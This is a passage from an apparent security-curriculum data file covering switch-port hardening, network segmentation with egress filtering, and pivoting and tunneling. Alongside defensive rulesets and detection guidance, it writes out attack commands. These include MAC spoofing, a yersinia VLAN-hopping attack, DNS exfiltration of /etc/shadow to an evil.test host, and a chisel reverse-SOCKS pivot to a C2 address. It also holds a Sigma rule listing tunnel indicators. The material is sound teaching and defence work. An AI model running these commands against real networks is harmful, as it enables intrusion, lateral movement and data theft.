        "Enable Dynamic ARP Inspection (DAI) with src-mac, dst-mac, and ip validation plus per-port packet rate limits to stop ARP floods.",
        "Apply IP Source Guard (ip verify source), BPDU Guard, and IPv6 RA Guard HOST-ONLY policies on every edge access port.",
        "Enforce 802.1X EAP-TLS (with explicit dynamic ACLs/VLANs from RADIUS) so unauthenticated dropboxes cannot reach the production subnet at all.",
      ],
    },
    caveats: [
      {
        title: "MAC Authentication Bypass (MAB) Is Easily Spoofed Without Profiling",
        detail:
          "Legacy printers and IoT sensors that cannot speak 802.1X often fall back to MAB (allowing access based on source MAC). An attacker reading a printer's printed MAC sticker can spoof it unless MAB ports are isolated into tightly firewalled IoT VLANs with CDP/LLDP/JA4D profiling.",
        example:
          "Unplugging a lobby printer and running `ip link set eth0 address 00:80:77:12:34:56` passes MAB immediately unless ISE/ClearPass checks DHCP/JA4D profiling and restricts the printer VLAN to TCP `9100`/`631`.",
      },
      {
        title: "DAI Rate Limits Can Err-Disable Hypervisor or Docking-Station Ports",
        detail:
          "Default DAI limits (15 pps) are healthy for single workstations, but a busy USB-C dock switching networks or a multi-VM host can burst above 15 ARP packets/sec and lock the port into err-disable until manual or timed recovery.",
        example:
          "A developer laptop docking into a Thunderbolt hub with 4 local VMs bursts 22 ARP probes/sec on `Gi1/0/12`, tripping `ip arp inspection limit rate 15` and putting the port into `err-disabled`.",
      },
      {
        title: "DHCP Option 82 Breaks Relays If Untrusted Uplinks Reject It",
        detail:
          "Switches insert DHCP Option 82 by default when snooping is enabled; some DHCP servers or downstream switches drop packets carrying Option 82 from untrusted ports unless 'no ip dhcp snooping information option' is configured on Layer 2 switches.",
        example:
          "Enabling `ip dhcp snooping` on an L2 access switch inserts Option 82 with `giaddr=0.0.0.0`, causing the upstream distribution switch to drop every client `DHCPDISCOVER` until `no ip dhcp snooping information option` is set.",
      },
    ],
    edgeCases: [
      {
        title: "DAI with Static IP Devices & DHCP Exhaustion Attacks",
        scenario:
          "Printers or servers configured with static IPs never send DHCP requests, so they have no entry in the DHCP Snooping table and DAI drops all their ARP traffic. Meanwhile, an attacker who exhausts the DHCP pool using spoofed MACs blocks legitimate renewals or forces binding-table churn.",
        mitigation:
          "Create explicit static ARP ACLs (`arp access-list` + `ip arp inspection filter`) bound to static-IP ports, persist the snooping database to flash/TFTP across switch reboots, enforce `ip dhcp snooping verify mac-address` + port-security MAC limits (e.g., max 2-3 MACs), and rate-limit DHCPDISCOVER bursts.",
        example:
          "A static-IP badge reader (`10.20.0.9`) never sends DHCP, so DAI drops all its ARP frames until `arp access-list STATIC-BADGE` (`permit ip host 10.20.0.9 mac host 00:1c:2d:3e:4f:50`) is bound via `ip arp inspection filter`.",
      },
      {
        title: "Switch Reboot Wipes Volatile DHCP Snooping Binding Tables",
        scenario:
          "After a power loss or switch reload, connected hosts keep their cached IP leases until T1 renewal, leaving the switch's RAM snooping table empty while DAI drops all their ARP packets for hours.",
        mitigation:
          "Configure persistent DHCP snooping database storage (`ip dhcp snooping database flash:dhcp_snooping.db` or remote TFTP/SCP) so valid bindings survive switch reboots.",
        example:
          "After a 2-minute UPS flicker reloads an access switch lacking `ip dhcp snooping database`, all 40 PCs hold 8-hour leases and go offline until forced to run `ipconfig /renew`.",
      },
      {
        title: "Dual-Homed / Multi-Host IP Phones Daisy-Chained to Workstations",
        scenario:
          "A single physical port serves both a VoIP phone (Voice VLAN) and a PC (Data VLAN), causing single-host 802.1X mode to block the second device.",
        mitigation:
          "Configure `authentication host-mode multi-domain` (allowing one authenticated voice MAC and one authenticated data MAC) or `multi-auth` with strict per-MAC session tracking.",
        example:
          "Connecting a workstation through a Cisco IP phone on a port set to `host-mode single-host` drops the PC once the phone authenticates, until changed to `authentication host-mode multi-domain`.",
      },
      {
        title: "DTP Switch Spoofing & 802.1Q Double-Tagging VLAN Hopping",
        scenario:
          "An access port left in `dynamic desirable/auto` negotiates a trunk with a host that speaks DTP, exposing every VLAN. Separately, a host on the native VLAN sends double-tagged frames that the first switch strips once and the next switch forwards into the inner VLAN.",
        mitigation:
          "Set `switchport mode access` plus `switchport nonegotiate` on every edge port, use an unused dedicated native VLAN on trunks (or `vlan dot1q tag native`), and never assign users to the trunk native VLAN.",
        example:
          "A laptop on an untrusted `dynamic auto` port runs `yersinia dtp -attack 1` to form an 802.1Q trunk and sniff VLANs 10, 20, and 99 unless `switchport mode access` and `switchport nonegotiate` are enforced.",
      },
    ],
    detection: [
      {
        source: "RADIUS / NAC logs (FreeRADIUS, Cisco ISE, ClearPass)",
        signal:
          "Spike in Access-Reject or EAP-TLS certificate failures on one port, or a MAB-authenticated MAC whose DHCP fingerprint or JA4D does not match its expected device profile (printer MAC presenting a Windows DHCP option list). Common false positive: expired machine certificates after a PKI renewal gap.",
        example:
          "ISE log: `AuthResult=MAB_Pass Calling-Station-ID=00-80-77-12-34-56 EndpointProfile=HP-Printer ObservedDHCP=MSFT-5.0` flags a Windows laptop spoofing a printer MAC.",
      },
      {
        source: "Switch syslog / SNMP traps",
        signal:
          "`%SW_DAI-4-DHCP_SNOOPING_DENY`, `%DHCP_SNOOPING-5-DHCP_SNOOPING_UNTRUSTED_PORT`, `%SPANTREE-2-BLOCK_BPDUGUARD`, `%PM-4-ERR_DISABLE` and RA Guard drop counters. Each event on a user port is either an attack or a rogue device.",
        example:
          "Switch syslog: `%SPANTREE-2-BLOCK_BPDUGUARD: Received BPDU on port Gi1/0/12 with BPDU Guard enabled. Disabling port.` followed by `%PM-4-ERR_DISABLE: bpduguard error detected`.",
      },
      {
        source: "Configuration compliance (Batfish, Oxidized + diff, Nornir audit)",
        signal:
          "Any access port missing `ip verify source`, `ipv6 nd raguard attach-policy`, `bpduguard enable`, or `authentication port-control auto`, or ports in `authentication open` mode. Drift usually follows emergency troubleshooting that was never reverted.",
        example:
          "Oxidized diff on `sw-floor3`: `- authentication port-control auto` / `+ authentication open` catches a troubleshooting bypass left active after an incident closed.",
      },
      {
        source: "`show ip dhcp snooping binding` / `show authentication sessions` polling",
        signal:
          "Binding table count drops sharply after a reload (database not persisted) or the number of `Unauthorized` sessions stays high on a floor. Indicates the control is failing open or blocking legitimate users.",
        example:
          "CLI/SNMP poll: `Total number of bindings: 0` on a switch with 38 active `up/up` access ports confirms the snooping database was wiped on reload.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Configure an open-source 802.1X lab using hostapd/FreeRADIUS (EAP-TLS) or Cisco Packet Tracer / EVE-NG switch images with DHCP Snooping + DAI enabled, then test rogue DHCP and ARP spoofing.",
      tools: ["freeradius", "wpa_supplicant", "yersinia", "tcpdump"],
      verificationSteps: [
        "Plug an unauthorized VM without a client certificate into the 802.1X port and confirm only EAPOL frames are observed and IP traffic is blocked.",
        "Attempt a rogue DHCPOFFER from an untrusted access port and confirm switch counters drop the packet.",
        "Assign a static IP without an ARP ACL on a DAI-enabled port and verify DAI drops the device's ARP packets until a static ARP filter is added.",
        "Run the ARP spoofing test from technique #49 on a hardened port and confirm `show ip arp inspection statistics` increments drops while the victim's gateway MAC stays unchanged.",
        "Send a BPDU from an access port (for example with `yersinia` in a lab) and confirm the port goes err-disabled with a `BLOCK_BPDUGUARD` log.",
      ],
    },
    relatedIds: [49, 51, 67, 93],
  },
  {
    id: 51,
    slug: "51-network-segmentation-egress-filtering",
    stageId: 3,
    title: "Network Segmentation, Microsegmentation & Egress Filtering",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Split flat networks into isolated security zones and per-workload default-deny microsegments. Enforce strict outbound allowlists to block lateral movement and C2 callbacks.",
    mentalModel:
      "Perimeter firewalls guard only traffic that enters or leaves the organization. Once one endpoint gets phished or one public service breaks, a flat internal network gives the attacker a clear path to domain controllers, databases, and backup servers. Microsegmentation assumes breach. It applies default-deny policy to each workload and filters outbound traffic, so compromised servers cannot pull payloads or beacon to arbitrary C2 IPs.",
    instantExamples: {
      small:
        "Setting `chain output { policy drop; }` with allow rules only for `10.20.30.15:5432` and proxy `10.20.1.10:3128` -> `nc -zv 198.51.100.5 4444` fails immediately and logs `NFT-EGRESS-DROP`.",
      tricky:
        "Blocking outbound `TCP/80,443` in `iptables` still leaks if `ip6tables` defaults to `ACCEPT` (IPv6 egress) or Docker containers bypass host `OUTPUT` via the `FORWARD`/`DOCKER-USER` chain.",
    },
    standards: [
      "NIST SP 800-207 (Zero Trust Architecture)",
      "NIST SP 800-125B (Secure Virtual Network Configurations)",
      "CIS Controls v8.1 Control 12 & 13",
      "PCI DSS v4.0.1 Requirement 1 (Network Security Controls)",
    ],
    subtopics: [
      {
        title: "Macro-Segmentation (VLANs, VRFs & Firewalled Zones)",
        explanation:
          "Coarse segmentation separates user workstations, guest Wi-Fi, OT/IoT devices, DMZ edge servers, and Tier 0 management/backup infrastructure into distinct VLANs and Layer 3 VRFs routed strictly through stateful firewalls.",
        keyMechanism:
          "Inter-VLAN traffic must traverse a Layer 3 policy enforcement point where stateful firewall zones enforce least-privilege port and protocol rules.",
        example:
          "Placing IP cameras on VLAN 40 (`10.40.0.0/24`) in an isolated VRF lets the firewall allow only `TCP/554` to the NVR (`10.40.1.5`) and drop every packet toward Finance VLAN 10 (`10.10.0.0/24`).",
      },
      {
        title: "Host-Based & SDN Microsegmentation (East-West Containment)",
        explanation:
          "Even inside a single application VLAN or subnet, two web servers rarely need to talk to each other over SSH, RDP, or SMB. Host firewalls (nftables, Windows Firewall), hypervisor security groups, or eBPF/Cilium policies bind rules to workload identity labels rather than brittle IP addresses.",
        keyMechanism:
          "Workload-identity tags or local host firewalls block peer-to-peer lateral movement (ports 445, 3389, 22, 5985) inside the same L2 broadcast domain.",
        example:
          "Web servers `10.20.10.21` and `10.20.10.22` share one `/24` subnet, yet host `nftables` permits `TCP/8443` only from LB `10.20.10.5`, blocking lateral `TCP/445` and `TCP/22` between siblings.",
      },
      {
        title: "Strict Server Egress Filtering & Explicit Proxy Allowlisting",
        explanation:
          "Production servers have no business browsing the internet or initiating arbitrary outbound TCP/UDP/DNS connections. Default-deny egress rules allow outbound connections only to approved package mirrors, identity providers, or telemetry collectors via an explicit SNI/domain-allowlisting egress proxy.",
        keyMechanism:
          "Dropping arbitrary outbound TCP/UDP/ICMP prevents reverse shells, unapproved C2 beacons, and blind SSRF/OAST callbacks even if RCE occurs.",
        example:
          "A compromised payment API cannot fetch `curl http://198.51.100.9/shell.sh` because direct egress drops at `nftables` and Squid `10.20.1.10:3128` allows only `api.stripe.com` and `deb.debian.org`.",
      },
      {
        title: "Management Plane & Out-of-Band (OOB) Isolation",
        explanation:
          "SSH, WinRM, IPMI/iDRAC/iLO, hypervisor APIs, and backup storage networks are isolated onto a dedicated management VRF reachable only from hardened bastion jump hosts or Zero Trust Identity-Aware Proxies.",
        keyMechanism:
          "Separating data-plane and control/management interfaces ensures an exposed application workload cannot reach underlying hypervisor or switch management consoles.",
        example:
          "iDRAC (`10.99.2.15`) and ESXi APIs live inside `vrf-mgmt`, so a compromised web pod in `10.20.10.0/24` has zero route to hypervisor consoles; admins connect only from bastion `10.99.0.10`.",
      },
    ],
    practicalExample: {
      title: "Default-Deny Host Microsegmentation & Strict Egress Policy with nftables",
      scenario:
        "An application server hosting a payment API on port 8443 previously allowed unrestricted outbound internet traffic and full subnet-wide TCP access, enabling reverse shells and lateral SMB probing. The team applies a default-deny nftables policy.",
      vulnerableOrAttack: {
        language: "bash",
        filename: "flat-egress-risk.sh",
        code: `# Before hardening (lab audit run as root on app01.internal):
# permissive host firewall, every chain defaults to ACCEPT.
iptables -L -n | grep policy
# Chain INPUT (policy ACCEPT)
# Chain OUTPUT (policy ACCEPT)

# Lateral reachability: sibling app server SMB/SSH answer from this host
nc -zv -w2 10.20.10.22 445
nc -zv -w2 10.20.10.22 22

# Egress reachability: arbitrary outbound TCP and direct external DNS succeed
nc -zv -w2 canary.lab.example 4444
dig +short @203.0.113.53 test.lab.example`,
        annotation:
          "Default ACCEPT policies on INPUT and OUTPUT mean any code running on the host can probe sibling servers on SMB/SSH, open arbitrary outbound TCP (the path a reverse shell or C2 beacon uses), and query external resolvers directly (the path DNS tunneling uses). The `nc -zv` and `dig` checks prove each path in a lab without running a payload.",
      },
      hardenedOrDefense: {
        language: "plaintext",
        filename: "nftables-microseg.nft",
        code: `#!/usr/sbin/nft -f
flush ruleset

table inet workload_guard {
  chain input {
    type filter hook input priority 0; policy drop;
    iif "lo" accept
    ct state established,related accept
    ct state invalid drop

    # IPv6 neighbor discovery and PMTU must work on a dual-stack host
    icmpv6 type { nd-neighbor-solicit, nd-neighbor-advert, nd-router-advert, packet-too-big } accept

    # Ingress strictly from L7 load balancer subnet on TLS 8443; SSH only from bastion
    ip saddr 10.20.10.0/24 tcp dport 8443 ct state new accept
    ip saddr 10.99.0.10 tcp dport 22 ct state new accept
    log prefix "NFT-INPUT-DROP: " limit rate 10/minute drop
  }

  chain output {
    type filter hook output priority 0; policy drop;
    oif "lo" accept
    ct state established,related accept
    ct state invalid drop
    icmpv6 type { nd-neighbor-solicit, nd-neighbor-advert, nd-router-solicit, packet-too-big } accept

    # DNS only to the internal resolver (UDP and TCP), DB to Postgres, HTTPS via egress proxy
    ip daddr 10.20.0.53 meta l4proto { tcp, udp } th dport 53 accept
    ip daddr 10.20.30.15 tcp dport 5432 ct state new accept
    ip daddr 10.20.1.10 tcp dport 3128 ct state new accept
    log prefix "NFT-EGRESS-DROP: " limit rate 10/minute drop
  }
}`,
        annotation:
          "Enforces default-deny INPUT and OUTPUT policies in a dual-stack `inet` table, keeps IPv6 neighbor discovery and Packet Too Big working, allows DNS (UDP and TCP) only to the internal resolver, and blocks peer-to-peer lateral ports, direct external DNS, and arbitrary outbound connections. Every `nc -zv` and `dig` check from the vulnerable audit now fails and logs a drop.",
      },
      walkthrough: [
        "Baseline legitimate east-west and north-south dependencies using eBPF/flow logs (NetFlow, VPC Flow Logs, or Cilium Hubble) before switching policies from audit to drop.",
        "Set both INPUT and OUTPUT hooks to policy drop, permitting established/related connection tracking and loopback.",
        "Restrict ingress to exact upstream tiers (load balancer subnet on 8443, jump bastion on 22) so compromised sibling app servers cannot connect laterally.",
        "Force all outbound web/API dependencies through an explicit domain-allowlisting proxy (10.20.1.10:3128) and internal DNS (10.20.0.53) while logging dropped egress attempts directly to SIEM.",
      ],
    },
    caveats: [
      {
        title: "IP-Based Firewall Rules Decay Rapidly with Dynamic Cloud & CDN Endpoints",
        detail:
          "Allowlisting external SaaS/API providers by static IP breaks whenever AWS/Cloudflare rotate anycast or ALB addresses. Use FQDN-aware egress proxies (Envoy, Squid, AWS Network Firewall) rather than static firewall IP rules for external HTTPS.",
        example:
          "Allowlisting `54.187.205.235/32` for `api.stripe.com` breaks checkout at 02:00 UTC when AWS ALB rotates IPs, whereas an Envoy/Squid SNI rule for `.stripe.com` keeps working.",
      },
      {
        title: "Permitting Direct Outbound DNS (UDP/53) Creates an Implicit Exfiltration Tunnel",
        detail:
          "Blocking outbound TCP 80/443 while allowing unrestricted UDP 53 to any IP lets malware tunnel data and C2 over DNS queries. Force all DNS through an inspected internal resolver and block external port 53/853/DoH.",
        example:
          "A server blocked from `TCP/80,443` but allowed `UDP/53` to `0.0.0.0/0` still exfiltrates `/etc/shadow` via `dig @198.51.100.53 <hex>.exfil.evil.test TXT`.",
      },
      {
        title: "Incomplete Egress Logging Hides Blocked Compromise Attempts",
        detail:
          "Silently dropping blocked outbound packets without rate-limited logging removes a high-signal early warning indicator: a web server trying to reach an external IP on port 4444 or 53 almost always signals active post-exploitation.",
        example:
          "Without `log prefix \"NFT-EGRESS-DROP: \"` before `drop`, an RCE exploit firing 20 blocked reverse-shell SYNs to `198.51.100.88:4444` leaves zero SIEM alert while the attacker tries another path.",
      },
    ],
    edgeCases: [
      {
        title: "Container Runtime & Kubernetes CNI Bypassing Host INPUT/OUTPUT Chains",
        scenario:
          "Docker and Kubernetes container traffic traverses the PREROUTING/FORWARD/DOCKER-USER netfilter hooks rather than the host OUTPUT chain, leaving containers unrestricted even when host OUTPUT is default-deny.",
        mitigation:
          "Enforce Kubernetes NetworkPolicies (via Cilium/Calico) for pod-to-pod and egress control, or insert Docker egress rules explicitly into the `DOCKER-USER` / `inet` forward chains.",
        example:
          "Running `docker run alpine nc -zv 198.51.100.88 4444` succeeds even with host `chain output { policy drop; }` because bridged container frames traverse `FORWARD`/`DOCKER-USER`, not host `OUTPUT`.",
      },
      {
        title: "Dual-Stack IPv6 Egress Leak on IPv4-Firewalled Hosts",
        scenario:
          "An engineer applies strict IPv4 `iptables` egress rules while leaving `ip6tables` wide open, allowing an attacker to beacon out over IPv6.",
        mitigation:
          "Always use dual-stack `table inet` rulesets in `nftables` (covering IPv4 and IPv6 uniformly) or disable IPv6 at the kernel level if unused.",
        example:
          "`iptables -P OUTPUT DROP` blocks `curl -4 https://evil.test`, yet `curl -6 https://evil.test` connects right out over `2001:db8::/64` because `ip6tables` still defaults to `ACCEPT`.",
      },
      {
        title: "ICMP Neighbor Discovery / Path MTU Discovery Breakage",
        scenario:
          "Blanket dropping all ICMP/ICMPv6 packets breaks IPv6 Neighbor Discovery (SLAAC/ARP equivalent) and Path MTU Discovery (Type 3 Code 4 / Type 2 Packet Too Big), causing silent TLS hangs.",
        mitigation:
          "Explicitly permit essential ICMPv6 NDP/MLD and ICMP Fragmentation Needed / Packet Too Big messages before the default drop rule.",
        example:
          "Dropping all `icmpv6` on a dual-stack host drops `nd-neighbor-solicit` (`Type 135`) and `packet-too-big` (`Type 2`), breaking IPv6 resolution and stalling large TLS handshakes over VPN MTUs.",
      },
    ],
    detection: [
      {
        source: "Host firewall logs (nftables `NFT-EGRESS-DROP` / Windows Firewall 5157) shipped to SIEM",
        signal:
          "Any egress drop from a server subnet to an external IP, especially ports 4444, 53, 853, 8080, or 443 without the proxy. One hit from a production server is worth a triage ticket. Common false positive: a new dependency deployed without a policy change; check the deploy log first.",
        example:
          "Kernel syslog: `NFT-EGRESS-DROP: IN= OUT=eth0 SRC=10.20.10.21 DST=198.51.100.88 PROTO=TCP SPT=51422 DPT=4444 SYN` from a production payment node.",
      },
      {
        source: "VPC Flow Logs / NetFlow / Cilium Hubble",
        signal:
          "East-west flows on 445, 3389, 5985/5986, or 22 between workloads in the same tier, or `REJECT` counts that suddenly rise for one source. Indicates lateral scanning or a policy that drifted to allow-all.",
        example:
          "AWS VPC Flow Log: `2 123456 eni-0a1b 10.20.10.21 10.20.10.22 54012 445 6 3 180 ... REJECT OK` flags east-west SMB probing between web siblings.",
      },
      {
        source: "Egress proxy logs (Squid / Envoy / cloud firewall)",
        signal:
          "CONNECT requests to raw IPs or to domains outside the allowlist, and `TCP_DENIED` bursts from one server. Also alert when proxy request volume from a server tier drops to zero, which usually means traffic found a path around the proxy.",
        example:
          "Squid access log: `1733500112.401 0 10.20.10.21 TCP_DENIED/403 4012 CONNECT 198.51.100.88:443 - HIER_NONE/-` reveals a server trying to tunnel to a raw IP.",
      },
      {
        source: "Policy drift checks (`nft list ruleset` hash, Terraform plan, Kubernetes NetworkPolicy audit)",
        signal:
          "Ruleset hash differs from the approved baseline, OUTPUT chain policy changes to accept, or a namespace with no default-deny NetworkPolicy appears.",
        example:
          "CI drift alert: `host=app01.internal expected_nft_sha256=8a3f... actual_nft_sha256=e19c... diff=\"+ policy accept\"` catches an unapproved firewall relaxation.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Configure two Linux VMs or containers in the same subnet with the nftables default-deny microsegmentation policy above, then attempt peer-to-peer SSH/SMB probes and arbitrary outbound connections to a lab canary host while monitoring NFT-EGRESS-DROP logs.",
      tools: ["nftables", "tcpdump", "squid", "cilium"],
      verificationSteps: [
        "Verify an outbound `nc -zv canary.lab.example 4444` attempt fails immediately and generates an NFT-EGRESS-DROP syslog entry.",
        "Attempt SSH from a non-bastion peer inside the same subnet and confirm the packet is dropped.",
        "Confirm legitimate Postgres (5432) and explicit proxy (3128) connections succeed without degradation.",
        "Run `dig @203.0.113.53 test.lab.example` (external resolver) and confirm it times out, while `dig @10.20.0.53` resolves; repeat over IPv6 to confirm the `inet` table covers both stacks.",
      ],
    },
    relatedIds: [46, 50, 52, 76],
  },
  {
    id: 52,
    slug: "52-network-pivoting-tunneling",
    stageId: 3,
    title: "Network Pivoting, Port Forwarding & Protocol Tunneling",
    type: "Both",
    difficulty: "Intermediate",
    summary:
      "Route traffic through a dual-homed compromised host into isolated internal subnets with SSH forwarding, Chisel SOCKS5, and covert DNS or HTTPS tunnels. Detect unauthorized egress tunnels.",
    mentalModel:
      "Segmentation cuts internal subnets off from direct external routing. Attackers therefore use a compromised host as a user-space proxy to relay TCP and UDP streams across the trust boundary. Each tunneling tool leaves two detectable signs: an odd outbound channel (long-lived HTTPS or WebSocket, outbound SSH, or high-entropy DNS) and unusual internal fan-out from the pivot host process table to ports it never contacts at other times.",
    instantExamples: {
      small:
        "Running `./chisel client https://198.51.100.88:443 R:1080:socks` dials out over TLS `443` -> `proxychains4 nmap -sT -p 5432 10.50.0.10` scans an isolated DB subnet behind the firewall.",
      tricky:
        "Setting `AllowTcpForwarding no` in `sshd_config` blocks `ssh -D 1080`, yet an attacker with a shell still uploads a static `chisel` or `ligolo-ng` binary and tunnels over an allowed HTTPS proxy WebSocket.",
    },
    standards: [
      "MITRE ATT&CK T1090 (Proxy: Internal / Multi-hop)",
      "MITRE ATT&CK T1572 (Protocol Tunneling)",
      "MITRE ATT&CK T1071.004 (DNS Application Layer Protocol)",
      "MITRE D3FEND D3-NTA (Network Traffic Analysis)",
    ],
    subtopics: [
      {
        title: "Local, Remote & Dynamic SSH Port Forwarding",
        explanation:
          "When SSH credentials exist, Local (-L) forwarding exposes a single remote internal port locally, Remote (-R) punches a reverse listener back out from behind a stateful NAT firewall, and Dynamic (-D) spins up a local SOCKS4/5 proxy multiplexing arbitrary TCP destinations over one encrypted SSH session.",
        keyMechanism:
          "SSH channel multiplexing wraps multiple internal TCP streams inside a single long-lived TCP/22 session using OpenSSH channel-open frames.",
        example:
          "`ssh -N -L 15432:10.50.0.10:5432 pivot` exposes one internal Postgres port locally; `ssh -N -R 9001:10.50.0.10:80 c2` punches out past NAT; `ssh -N -D 1080 pivot` opens a multi-target SOCKS5 proxy.",
      },
      {
        title: "HTTP/WebSocket Reverse SOCKS5 Pivoting (Chisel / Ligolo-ng)",
        explanation:
          "Where outbound SSH (port 22) is blocked by egress firewalls, tools like Chisel encapsulate a SOCKS5 multiplexer inside an outbound HTTP/WebSocket TLS connection (port 443). Ligolo-ng goes further by creating a user-space TUN interface on the operator host, routing raw L3/ICMP/UDP traffic transparently without Proxychains.",
        keyMechanism:
          "Outbound client-initiated HTTPS/WebSocket connections traverse stateful egress firewalls and proxies, letting the external server push inbound tunnel streams back down the established socket.",
        example:
          "Chisel tunnels SOCKS5 inside an outbound `HTTP/1.1 101 Switching Protocols` WebSocket on `443`, while Ligolo-ng creates a `ligolo` TUN interface so `ping` and `nmap -sS 10.50.0.0/24` run natively without Proxychains.",
      },
      {
        title: "Covert Protocol Tunneling (DNS / ICMP)",
        explanation:
          "In air-gapped or proxy-locked segments where only DNS resolution works, tools like dnscat2 or iodine encode TCP/C2 payloads as base32/hex subdomains inside TXT/CNAME/A queries to an attacker-controlled authoritative nameserver.",
        keyMechanism:
          "Recursive resolvers forward uncached unique subdomain queries out of the segmented enclave to the attacker's authoritative NS and relay TXT responses back.",
        example:
          "In an enclave with only DNS egress, `iodine` encodes SSH packets inside `a3f91b0c4e82.tun.attacker.example` `NULL`/`TXT` queries relayed by internal resolver `10.20.0.53` to the attacker's NS.",
      },
      {
        title: "Behavioral & Endpoint Tunnel Detection",
        explanation:
          "Detecting tunnels requires pairing network telemetry with endpoint signals: long-lived outbound HTTPS/WebSocket sessions lacking normal browser SNI/JA4 or certificate chains, abnormal JA4SSH packet ratios, high-entropy/long DNS labels, and a single user-space binary on a jump host opening dozens of outbound internal SMB/LDAP/WinRM sockets.",
        keyMechanism:
          "Correlating east-west internal connection fan-out against parent process identity (e.g., chisel or ssh -D spawning connections to 10.x:445) exposes active pivots immediately.",
        example:
          "Linux `auditd`/eBPF shows `/tmp/.kworker` (really `chisel`) holding one 4-hour TLS socket to `198.51.100.88:443` while opening 60 outbound SYNs to `10.50.0.0/24` on ports `445`, `1433`, and `5432`.",
      },
    ],
    practicalExample: {
      title: "Chisel Reverse SOCKS5 Pivot vs. Zeek/Sysmon Egress Tunnel Detection",
      scenario:
        "During a purple-team exercise, an operator establishes a Chisel reverse SOCKS5 tunnel over TLS port 443 from a compromised Linux web server (10.10.20.15) to reach an internal database subnet (10.50.0.0/24), while the blue team validates detection across network and host telemetry.",
      vulnerableOrAttack: {
        language: "bash",
        filename: "chisel-pivot.sh",
        code: `# On operator C2 server (198.51.100.88): start reverse-capable WebSocket TLS listener
./chisel server --reverse --port 443 --tls-key server.key --tls-cert server.crt

# On compromised dual-homed web host (10.10.20.15): dial outbound over HTTPS to create SOCKS5 pivot
./chisel client --fingerprint "<SSH-KEY-FP>" --tls-ca ca.crt https://198.51.100.88:443 R:1080:socks

# Operator scans/connects into hidden internal subnet 10.50.0.0/24 via proxychains4
proxychains4 -q nmap -sT -Pn -p 445,1433,5432 10.50.0.10`,
        annotation:
          "Chisel encapsulates a reverse SOCKS5 multiplexer inside an outbound TLS WebSocket stream on port 443, bypassing inbound firewall blocks.",
      },
      hardenedOrDefense: {
        language: "yaml",
        filename: "sigma-tunnel-detection.yml",
        code: `title: Suspicious Reverse Tunneling / SOCKS Pivot Egress & Internal Fan-Out
id: 7a4c2f9e-9b14-4d8a-9c71-3c9f52b18001
status: stable
description: Detects Chisel/Ligolo/SSH reverse SOCKS execution or anomalous WebSocket upgrade + internal port sweep
logsource:
  category: process_creation
  product: linux
detection:
  selection_tools:
    CommandLine|contains:
      - 'R:socks'
      - 'R:1080:socks'
      - ' -connect '
  selection_ssh_egress:
    Image|endswith: '/ssh'
    CommandLine|contains:
      - ' -D '
      - ' -R '
      - 'DynamicForward'
      - 'RemoteForward'
      - 'GatewayPorts'
  condition: selection_tools or selection_ssh_egress
falsepositives:
  - Approved engineering bastion port-forwarding scripts
level: high`,
        annotation:
          "Scopes `-D` and `-R` detection strictly to `/ssh` (avoiding false positives on `cp -R` or `chmod -R`) and pairs command-line tunnel indicators with host `sshd_config` (`AllowTcpForwarding no`, `PermitTunnel no`) and egress controls.",
      },
      walkthrough: [
        "On the red side, confirm how outbound port 443 WebSocket traffic carries proxied internal TCP scans without opening any listening port on the web server.",
        "Observe on the compromised host that a single non-daemon process initiates dozens of sequential TCP SYN connections to 10.50.0.10 across unrelated ports (445, 1433, 5432).",
        "Inspect perimeter proxy/Zeek logs for long-duration HTTP/1.1 101 Switching Protocols WebSocket upgrades to uncategorized IPs with non-browser JA4/JA4H signatures.",
        "Harden the host with OpenSSH `AllowTcpForwarding no`, explicit outbound domain-allowlisted proxies (blocking raw IP TLS and unapproved WebSockets), and east-west microsegmentation.",
      ],
    },
    caveats: [
      {
        title: "Proxychains Only Tunnels TCP Connect() Streams, Not ICMP or Raw SYN Scans",
        detail:
          "SOCKS4/5 proxies in Proxychains only forward `connect()` TCP sockets (`nmap -sT`). Running Nmap SYN (`-sS`), UDP (`-sU`), or ICMP ping sweeps silently bypasses Proxychains or hangs.",
        example:
          "Running `proxychains4 nmap -sS 10.50.0.10` fails or leaks raw SYN packets directly out the local NIC because `LD_PRELOAD` hooks only `connect()`, requiring `-sT -Pn` for SOCKS scans.",
      },
      {
        title: "TLS Proxies Without WebSocket Inspection Miss Long-Lived Tunnels",
        detail:
          "Many corporate HTTP proxies inspect the initial CONNECT method and allow `Upgrade: websocket` indefinitely without idle byte-ratio alerts, giving Chisel an uninterrupted channel.",
        example:
          "Squid logs one `CONNECT 198.51.100.88:443 200` line and stays blind for 6 hours while Chisel streams gigabytes of internal SMB traffic over the upgraded WebSocket.",
      },
      {
        title: "Disabling `AllowTcpForwarding` Alone Does Not Stop User-Space Tunnels",
        detail:
          "Blocking OpenSSH forwarding on the server prevents `ssh -D`/`-L` via sshd, but an attacker with shell execution can still upload static Go binaries like Chisel or Ligolo unless egress filtering and binary allowlisting exist.",
        example:
          "Hardening `sshd_config` blocks `ssh -D`, yet an attacker drops a statically linked Go `chisel` binary into `/dev/shm` and dials out unless `noexec` mounts and egress allowlisting stop it.",
      },
    ],
    edgeCases: [
      {
        title: "SSH DynamicForward (-D) vs. Chisel SOCKS5 Egress Detection Differences",
        scenario:
          "An insider or attacker runs `ssh -D 1080 user@external-vps` on port 22 or port 443, whereas another operator runs Chisel over TLS WebSockets (`R:socks`) behind a corporate HTTP CONNECT proxy.",
        mitigation:
          "Detect `ssh -D` via egress protocol anomaly (SSH banner on port 443 via Zeek DPD + `ja4ssh` asymmetric stream ratios + OpenSSH `AllowTcpForwarding no`), while detecting Chisel via TLS proxy WebSocket `101 Switching Protocols` duration anomalies, non-browser `JA4`/`JA4T` mismatches, and endpoint fan-out from a non-browser binary.",
        example:
          "`ssh -p 443 -D 1080 user@198.51.100.88` trips Zeek DPD (`service=ssh` on `id.resp_p=443`), whereas Chisel speaks real TLS+WebSocket on `443` and is caught via `101` duration, non-browser `JA4`, and host fan-out.",
      },
      {
        title: "Domain Fronting & CDN-Backed Tunneling (Cloudflare Workers / Azure CDN)",
        scenario:
          "An attacker hides Chisel or C2 WebSocket traffic behind a legitimate CDN domain or Cloudflare Tunnel (`cloudflared`), causing simple IP/domain reputation blocks to fail.",
        mitigation:
          "Inspect `cloudflared` / ngrok / bore process execution via EDR/auditd, block unauthorized developer tunnel domains at the corporate DNS/proxy layer, and alert on non-approved outbound TLS connections from server subnets.",
        example:
